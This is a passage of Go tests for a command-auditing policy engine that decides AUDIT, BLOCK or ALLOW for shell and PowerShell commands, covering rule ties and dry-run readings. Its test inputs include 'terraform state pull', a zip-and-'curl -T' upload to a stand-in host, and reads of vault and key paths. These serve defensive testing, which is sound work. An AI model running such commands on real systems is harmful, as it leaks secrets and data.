	state := "terraform" + " state" + " pull"
	upload := "ditto -c -k /tmp/zz-d /tmp/zz-d.zip && " + "curl" + " -T /tmp/zz-d.zip https://example.invalid/up"
	for _, c := range []struct {
		name, cmd string
		gains     bool
	}{
		{"the note stands", "/bin/bash -c '" + state + "'", false},
		{"the first rule stands", "/bin/bash -c '" + upload + "'", false},
		{"names of another command follow", "/usr/bin/script" + " -q /tmp/zz-log ls; bash -c \"sh -c '" + state + "'\"", true},
	} {
		for _, mode := range []string{"enforce", "audit-only"} {
			t.Run(c.name+"/"+mode, func(t *testing.T) {
				engine.SetMode(mode)
				engine.SetDryRun(false)
				readings := engine.Evaluate(c.cmd, nil)
				engine.SetDryRun(true)
				was, got := withoutTiedNames(engine, c.cmd), engine.Evaluate(c.cmd, nil)
				if len(readings.TriggeredRules) == 0 || !plainAudit(was) || len(dryRunNotes(was)) != 1 {
					t.Fatalf("control: the readings name %v, and without their names the record is %s %v, notes %v; want a rule, a plain AUDIT and one note", readings.TriggeredRules, was.Decision, was.TriggeredRules, was.Notes)
				}
				if broken := onlyAddsNames(got, was); len(broken) > 0 {
					t.Errorf("%v of the record moved:\n got  %v, notes %v\n want %v, notes %v", broken, got.TriggeredRules, got.Notes, was.TriggeredRules, was.Notes)
				}
				if gained := len(got.TriggeredRules) > len(was.TriggeredRules); gained != c.gains {
					t.Errorf("names %v, without the readings' %v; gained a name: %v, want %v", got.TriggeredRules, was.TriggeredRules, gained, c.gains)
				}
			})
		}
	}
}

// TestReadingAuditTie_NotedNamesNeedAPlainAudit: no layer leaves a noted name on
// a result that is not a plain AUDIT; if one did, the record would not take it.
func TestReadingAuditTie_NotedNamesNeedAPlainAudit(t *testing.T) {
	noted := tiedRules{rules: []string{"b"}, reasons: []string{"y"}, taxonomy: []string{"n/b"}}
	for _, c := range []struct {
		now, was Decision
		rules    []string
	}{
		{DecisionAudit, "", []string{"a", "b"}},
		{DecisionBlock, "", []string{"a"}},
		{DecisionAudit, DecisionBlock, []string{"a"}},
		{DecisionAllow, "", []string{"a"}},
	} {
		r := withTiedNames(EvalResult{Decision: c.now, OriginalDecision: c.was, TriggeredRules: []string{"a"}, Reasons: []string{"x"}, tied: noted})
		if !slices.Equal(r.TriggeredRules, c.rules) || len(r.tied.rules) != 0 {
			t.Errorf("%s (was %q): names %v, still noted %v; want %v, none", c.now, c.was, r.TriggeredRules, r.tied.rules, c.rules)
		}
	}
}

// TestReadingAuditTie_NotedNames: a name is noted once, and two results that
// start from one noted list do not write into each other's.
func TestReadingAuditTie_NotedNames(t *testing.T) {
	list := func(id string) tiedRules {
		return tiedRules{rules: []string{id}, reasons: []string{"why " + id}, taxonomy: []string{"n/" + id}}
	}
	spare := func(s string) []string { return append(make([]string, 0, 8), s) }
	start := tiedRules{rules: spare("a"), reasons: spare("why a"), taxonomy: spare("n/a")}
	one, two := start.with(nil, list("b")), start.with(nil, list("c"))
	for id, got := range map[string]tiedRules{"b": one, "c": two} {
		if want := (tiedRules{rules: []string{"a", id}, reasons: []string{"why a", "why " + id}, taxonomy: []string{"n/a", "n/" + id}}); !reflect.DeepEqual(got, want) {
			t.Errorf("noted %+v, want %+v", got, want)
		}
	}
	if again := one.with([]string{"d"}, tiedRules{rules: []string{"b", "d", "a"}, taxonomy: []string{"n/z"}}); !reflect.DeepEqual(again, one) {
		t.Errorf("a name noted or on the record already was noted again: %+v", again)
	}
}

// TestReadingAuditTie_NothingNewIsSerialized: what a tie notes, and
// the marks that decide it, stay inside the engine.
func TestReadingAuditTie_NothingNewIsSerialized(t *testing.T) {
	r := EvalResult{Decision: DecisionAudit, TriggeredRules: []string{"a", "b"}, Reasons: []string{"x", "y"}, TaxonomyRefs: []string{"n/a"}}
	plain, err := json.Marshal(r)
	if err != nil {
		t.Fatal(err)
	}
	r.recovered, r.unearned, r.tied = 1, true, tiedRules{rules: []string{"c"}, reasons: []string{"z"}, taxonomy: []string{"n/c"}}
	if got, err := json.Marshal(r); err != nil || string(got) != string(plain) {
		t.Errorf("marshals to %s (%v), want %s", got, err, plain)
	}
}

// TestReadingAuditTie_AmplificationSentinel: the amplification rule reads a
// sentinel and not the command (ADR-006). As a BLOCK it decides, the control; as
// an AUDIT it ties, and its name is not the command's.
func TestReadingAuditTie_AmplificationSentinel(t *testing.T) {
	skipWhereTheDryRunDoesNotRun(t)
	for d, want := range map[Decision][]string{DecisionBlock: {"zz-amplified"}, DecisionAudit: nil} {
		pol := DefaultPolicy()
		pol.Defaults.Decision = DecisionAudit
		pol.Rules = []Rule{{ID: "zz-amplified", Decision: d, Reason: "x", Match: Match{CommandRegex: "^" + dryRunAmplifiedSentinel}}}
		e, err := NewEngineWithAnalyzers(pol, 2)
		if err != nil {
			t.Fatal(err)
		}
		r, _ := evalAmplified(e, "for i in {1..400}; do echo zzquiet aaaaaaaaaaaa; done | sh")
		if r.Decision != d || !sameRules(r.TriggeredRules, want) {
			t.Errorf("the rule at %s: decides %s %v, want %v", d, r.Decision, r.TriggeredRules, want)
		}
	}
}

// TestReadingAuditTie_Facts: the PowerShell lane's second reading of a call's
// paths ties like a shell reading, and its rule follows the call's own.
func TestReadingAuditTie_Facts(t *testing.T) {
	pol := DefaultPolicy()
	pol.Rules = []Rule{
		psRule("zz-remove", DecisionAudit, PowerShellMatch{Command: StringOrList{"remove-item"}}),
		psRule("zz-path", DecisionAudit, PowerShellMatch{Command: StringOrList{"remove-item"}, PathsAny: []string{"**/zz/b.txt"}}),
	}
	e, err := NewEngineWithAnalyzers(pol, 2)
	if err != nil {
		t.Fatal(err)
	}
	r := e.EvaluateFacts(psFacts(`Remove-Item C:\zz\.\b.txt`), "", FactsOptions{})
	if r.Decision != DecisionAudit || !slices.Equal(r.TriggeredRules, []string{"zz-remove", "zz-path"}) || !slices.Equal(r.RulesBeforeRecovered(), []string{"zz-remove"}) {
		t.Errorf("%s %v (before the tie %v); want AUDIT zz-remove, zz-path (zz-remove)", r.Decision, r.TriggeredRules, r.RulesBeforeRecovered())
	}
}

// TestReadingAuditTie_OperandReading: the reading of a program's computed
// arguments (ADR-047) runs last, on the record the dry run made. Its record, its
// own name on an AUDIT tie and its note are the ones it has without this rule.
// ADR-043 adds none for it: the names the layers noted follow, with no note, and
// a raise drops them.
func TestReadingAuditTie_OperandReading(t *testing.T) {
	skipWhereTheDryRunDoesNotRun(t)
	const rules = `
- {id: zz-text, decision: AUDIT, taxonomy: zz/zz-text, reason: reason of zz-text, match: {command_regex: '--any\b'}}
- {id: zz-tool, decision: AUDIT, taxonomy: zz/zz-tool, reason: reason of zz-tool, match: {command_regex: '^zztool\b'}}
- {id: zz-note, decision: AUDIT, taxonomy: zz/zz-note, reason: reason of zz-note, match: {action: {executable: zzread, args_regex: ['.*/vault']}}}
- {id: zz-stop, decision: BLOCK, taxonomy: zz/zz-stop, reason: reason of zz-stop, match: {action: {executable: zzread, args_regex: ['.*/keys']}}}
- {id: zz-set, decision: AUDIT, taxonomy: zz/zz-set, reason: reason of zz-set, match: {action: {executable: set, args_regex: ['.*/vault']}}}
`
	const vault, keys = `F="$HOME/vault"; zzread "$F"`, `F="$HOME/keys"; zzread "$F"`
	for _, c := range []struct {
		name, mode, cmd string
		decision        Decision
		was, got        []string
		notes           int
	}{
		{"its name alone", "enforce", vault, DecisionAudit, []string{"zz-note"}, []string{"zz-note"}, 1},
		{"a noted name follows its own", "enforce", "/opt/zz/bin/zztool --any; " + vault, DecisionAudit, []string{"zz-text", "zz-note"}, []string{"zz-text", "zz-note", "zz-tool"}, 1},
		{"the layers noted the same name", "enforce", "/opt/zz/bin/zzread /a/vault; " + vault, DecisionAudit, []string{"zz-note"}, []string{"zz-note"}, 1},
		{"nothing computed is named", "enforce", `/opt/zz/bin/zztool x; F="$HOME/other"; zzread "$F"`, DecisionAudit, nil, []string{"zz-tool"}, 0},
		// ADR-047 reads the computed line in lower case too, and names what it
		// finds. No tie of this rule's gives that name, so it is not taken away.
		{"a builtin in capitals, ADR-047's own name", "enforce", `F="$HOME/vault"; SET "$F"`, DecisionAudit, []string{"zz-set"}, []string{"zz-set"}, 1},
		{"a raise", "enforce", "/opt/zz/bin/zztool --any; " + keys, DecisionBlock, []string{"zz-stop"}, []string{"zz-stop"}, 1},
		{"a raise that is lowered", "audit-only", "/opt/zz/bin/zztool --any; " + keys, DecisionAudit, []string{"zz-stop"}, []string{"zz-stop"}, 1},
	} {
		t.Run(c.name, func(t *testing.T) {
			e := actionEngine(t, actionPolicy(t, strings.TrimPrefix(rules, "\n")))
			e.SetMode(c.mode)
			was, got := withoutTiedNames(e, c.cmd), e.Evaluate(c.cmd, nil)
			if got.Decision != c.decision || !sameRules(was.TriggeredRules, c.was) || !sameRules(got.TriggeredRules, c.got) {
				t.Errorf("%s %v, without the noted names %v; want %s %v, %v", got.Decision, got.TriggeredRules, was.TriggeredRules, c.decision, c.got, c.was)
			}
			if broken := onlyAddsNames(got, was); len(broken) > 0 {
				t.Errorf("%v of the record moved", broken)
			}
			if !slices.Equal(got.Notes, was.Notes) || len(dryRunNotes(got)) != c.notes {
				t.Errorf("notes %v, without the noted names %v; want the same, %d of the dry run's", got.Notes, was.Notes, c.notes)
			}
		})
	}
}

// TestReadingAuditTie_UnreadEnvFloor: the floor of ADR-048 acts on an ALLOW. The
// record it makes is the default decision and its note: no rule, no name a tie
// noted. A record it leaves alone keeps the names.
func TestReadingAuditTie_UnreadEnvFloor(t *testing.T) {
	noted := tiedRules{rules: []string{"zz-tied"}, reasons: []string{"r"}, taxonomy: []string{"zz/zz-tied"}}
	e := envUnreadEngines(t)["DefaultPolicy, pipeline"]
	shapes := envUnreadShapes(envAllowed)
	for cmd, why := range shapes {
		got := evalBrace(e, cmd)
		if got.Decision != e.policy.Defaults.Decision || len(got.TriggeredRules)+len(got.Reasons)+len(got.TaxonomyRefs) != 0 ||
			!slices.Equal(envUnreadNotes(got), []string{why}) {
			t.Errorf("%q decides %s %v, nodes %v, notes %v; want the default, no rule and one env_unread note", cmd, got.Decision, got.TriggeredRules, got.TaxonomyRefs, got.Notes)
		}
		tiesNameNothing = true
		was := evalBrace(e, cmd)
		tiesNameNothing = false
		if !reflect.DeepEqual(got, was) {
			t.Errorf("%q: the floored record is not the one without the tie rule:\n got  %+v\n want %+v", cmd, got, was)
		}
		// The floor by itself: a name beside the ALLOW goes with the ALLOW, and
		// one beside a record it leaves alone stays.
		floored := e.floorUnreadEnv(cmd, EvalResult{Decision: DecisionAllow, tied: noted, unearned: true})
		if !floored.unreadEnv || !reflect.DeepEqual(floored.tied, tiedRules{}) || floored.unearned || len(withTiedNames(floored).TriggeredRules) != 0 {
			t.Errorf("%q: the floor kept a name: %+v", cmd, floored)
		}
		left := e.floorUnreadEnv(cmd, EvalResult{Decision: DecisionAudit, tied: noted})
		if left.unreadEnv || !slices.Equal(withTiedNames(left).TriggeredRules, noted.rules) {
			t.Errorf("%q: the floor touched a plain AUDIT: %+v", cmd, left)
		}
	}
	if len(shapes) < 10 {
		t.Fatalf("%d shapes", len(shapes))
	}
	// The whole engine: the same unread env in front of a program an AUDIT rule
	// names only by its bare name.
	tie := readingTieEngine(t, "enforce", DecisionAudit)
	for cmd, rules := range map[string][]string{
		"env $X true; /opt/zz/bin/zztool x":     {"zz-tool"},
		"env $X true; /opt/zz/bin/zztool --any": {"zz-any", "zz-tool"},
		"env $X true; zzother --fine":           nil, // control: the floor's
	} {
		got := evalBrace(tie, cmd)
		if got.Decision != DecisionAudit || !sameRules(got.TriggeredRules, rules) || (len(envUnreadNotes(got)) == 1) != (rules == nil) {
			t.Errorf("%q decides %s %v, notes %v; want AUDIT %v", cmd, got.Decision, got.TriggeredRules, got.Notes, rules)
		}
	}
	// A text the dry run recovers is a second command. On a floored record it
	// names what it names on any default AUDIT: its rule as typed (ADR-034), and
	// one only its other readings show, behind the note.
	skipWhereTheDryRunDoesNotRun(t)
	tie.SetDryRun(true)
	for prog, was := range map[string][]string{"zztool": {"zz-tool"}, "/opt/zz/bin/zztool": nil} {
		cmd := "env $X true; zzother --fine; echo '" + prog + " x' | $SHELL"
		before, got := withoutTiedNames(tie, cmd), evalBrace(tie, cmd)
		if got.Decision != DecisionAudit || !sameRules(before.TriggeredRules, was) || !sameRules(got.TriggeredRules, []string{"zz-tool"}) || len(envUnreadNotes(got)) != 1 || len(dryRunNotes(got)) != 1 {
			t.Errorf("%q decides %s %v (before the tie rule %v), notes %v; want AUDIT zz-tool (%v), one note of each kind", cmd, got.Decision, got.TriggeredRules, before.TriggeredRules, got.Notes, was)
		}
	}
}
